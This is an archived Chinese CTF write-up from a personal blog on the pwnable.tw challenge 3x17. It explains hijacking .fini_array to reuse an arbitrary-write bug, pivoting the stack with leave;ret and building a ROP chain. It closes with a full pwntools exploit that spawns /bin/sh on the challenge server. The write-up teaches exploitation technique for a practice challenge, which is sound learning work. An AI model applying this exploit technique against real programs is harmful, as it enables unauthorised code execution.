---
title: 从 pwnable.tw——3x17 学习 .fini_array
author: BeaCox
blog_name: BeaCox's Blog
blog_url: https://blog.beacox.space/
source_url: https://blog.beacox.space/posts/fini_array
published_at: '2024-06-19'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- PWN
- ROP
- .fini_array
summary: 记录一次 pwnable.tw 解题过程中对以前未使用过的技术的学习。
license: 版权归原作者所有
content_hash: sha256:d85d446f60570d831b4c833b4d74ff735f6f19fcc2ce45c6541ebad4f154a88d
---

> **原文标题**：从 pwnable.tw——3x17 学习 .fini_array
> **作者 / 博客**：BeaCox（[BeaCox's Blog](https://blog.beacox.space/)）
> **原文链接**：<https://blog.beacox.space/posts/fini_array>
> **发布日期**：2024-06-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

尽管 [pwnable.tw](https://pwnable.tw/challenge/)已经很久没更新新题，这上面的题目放到现在~~对我而言~~也仍然是很有趣的。在解 3x17 这道题的时候，用到了之前从没用过的 **fini_array hijack**，因此记录一下。

## 预分析 [#](#%e9%a2%84%e5%88%86%e6%9e%90)

`checksec` 结果：

```bash
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

`file` 结果：

```bash
3x17: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 3.2.0, BuildID[sha1]=a9f43736cc372b3d1682efa57f19a4d5c70e41d3, stripped
```

- PIE 未启用：不用泄露程序基地址
- canary 未启用：如果有栈溢出可以直接利用
- 静态链接：没有 libc

## 程序功能分析 [#](#%e7%a8%8b%e5%ba%8f%e5%8a%9f%e8%83%bd%e5%88%86%e6%9e%90)

```c
  if ( byte_4B9330 == 1 )
  {
    write_func(1u, "addr:", 5uLL);
    read_func(0, buf, 0x18uLL);
    v4 = (char *)(int)bytes_to_addr(buf);
    write_func(1u, "data:", 5uLL);
    read_func(0, v4, 0x18uLL);
    result = 0;
  }
```

程序很直接地提供了一次任意地址写的机会，又称 **Write What Where (WWW)** 。不过我们没有栈空间地址泄露，因此暂时无法直接利用栈来直接控制代码流。

GOT 表劫持？没有 `system` 函数。但是 `Partial RELRO` 可不仅仅意味着可以利用 GOT 表劫持，也意味着可以使用 **fini_array 劫持**。

## `.fini_array` [#](#fini_array)

`.fini_array` 是什么？简单来说，它是一个函数指针数组，一旦程序退出就会运行其中的函数，不过是按倒序方式，例如先运行 `.fini_array[1]` 再运行 `.fini_array[0]` 。只要我们能覆写该数组中的函数指针，我们就能劫持代码流。

### 无限循环 [#](#%e6%97%a0%e9%99%90%e5%be%aa%e7%8e%af)

很多时候题目（例如这题）中的漏洞指利用一次是不够我们 capture the flag 的，因此我们需要达到漏洞的重复利用。以这题为例，我们可以构造：`.fini_array[0] == __libc_csu_fini &&.fini_array[1] == main`

1. 当程序退出时，先执行 `main` 函数，任意写包含于其中（尽管会检查`0x4B9330`地址处是否为1，但其类型为 byte/uint8，因此`1+16 == 1`，我们不必担心）。
2. 然后执行 `__libc_csu_fini` 函数。该函数的作用就是调用所有 `.fini_array` 中的函数，于是回到步骤1。因此形成了无限循环。

### 如何定位`.fini_array`和`__libc_csu_fini` 的地址？ [#](#%e5%a6%82%e4%bd%95%e5%ae%9a%e4%bd%8dfini_array%e5%92%8c__libc_csu_fini-%e7%9a%84%e5%9c%b0%e5%9d%80)

```bash
readelf -S ./3x17 | grep .fini_array
```

`-S` 可以显示各个段的 header 。

在 `start` 函数中找到：

```c
  sub_401EB0(
    (unsigned int)main,
    v4,
    (unsigned int)&retaddr,
    (unsigned int)sub_4028D0,
    (unsigned int)sub_402960,
    a3,
    (__int64)&v5);
  __halt();
```

```
# in the `start`, there is a `_libc_start_main`
# the `_libc_start_main`'s 4th and 5th arg is `_libc_csu_init`, `_libc_csu_fini`
```

根据经验`sub_401EB0`为`__libc_start_main`，而`__libc_start_main` 的第 4 和第 5 个参数分别是 `__libc_csu_init` 和 `__libc_csu_fini`。

## ROP [#](#rop)

我们现在拥有了无限次任意地址写的机会，也知道如何利用 `.fini_array` 来劫持代码流，接下来做什么？

首先，静态链接的 ELF 最不缺的就是 gadgets。我们很容易找到 pop 各种寄存器以及 `syscall` 的 gadgets。很容易构造 ROP chain 。那么离 get shell 就只差——栈。

我们需要将 ROP chain 放到栈上去。`__libc_csu_fini` 函数为我们创造了条件：

```assembly
push    rbp
lea     rax, unk_4B4100
lea     rbp, off_4B40F0
push    rbx
...
```

以上是 `__libc_csu_fini` 函数的开头，其中`lea rbp, off_4B40F0`中的`0x4B40F0`就是 `.fini_array` 的起始地址。换言之，在运行完 `__libc_csu_fini` 函数后，`rbp` 的值为 `.fini_array` 的起始地址。接下来只要利用 `leave ; ret` 就可以让返回地址为 `fini_array + 0x8`。因为 `leave == mov rsp, rbp ; pop rbp`。

1. `mov rsp, rbp` : `rsp = rbp = .fini_array`
2. `pop rbp` : `rbp = .fini_array[0]`, `rsp = .fini_array + 0x8`
3. `ret` : `rip = rsp = .fini_array + 0x8`

因此只要令`.fini_array[0]` 处为`leave ; ret` gadget 的地址，且从`.fini_array + 0x8` 开始为 ROP chain 即可 get shell 。

## exploit [#](#exploit)

由于只是一道 150 分的题，根据 pwnable.tw 的规则可以公开代码用于参考：

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./3x17")

context.binary = exe

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.DEBUG:
            gdb.attach(r)
    else:
        r = remote("chall.pwnable.tw", 10105)

    return r

def www(r,addr,data):
    r.sendafter(b"addr:",str(addr).encode())
    r.sendafter(b"data:",data)

def main():
    args.LOCAL = False
    r = conn()
    # `readelf -S ./3x17` to find the addr of .fini_array
    # in the `start`, there is a `__libc_start_main`
    # the `__libc_start_main`'s 4th and 5th arg is `__libc_csu_init`, `__libc_csu_fini`

    fini_array = 0x4b40f0
    libc_csu_fini = 0x402960
    main = 0x401b6d
    leave_ret_addr = 0x401c4b
    pop_rdi = 0x401696
    pop_rsi = 0x406c30
    pop_rdx = 0x446e35
    pop_rax = 0x41e4af
    syscall = 0x4022b4

    # stage1: eternal loop
    www(r,fini_array,flat(libc_csu_fini,main))

    # stage2: rop chain
    www(r, fini_array + 0x10, flat(fini_array+0x50, pop_rsi, 0))
    www(r, fini_array + 0x28, flat(pop_rdx, 0, pop_rax))
    www(r, fini_array + 0x40, flat(0x3b, syscall) + b'/bin/sh\x00')
    www(r, fini_array, flat(leave_ret_addr, pop_rdi))

    r.interactive()

if __name__ == "__main__":
    main()
```
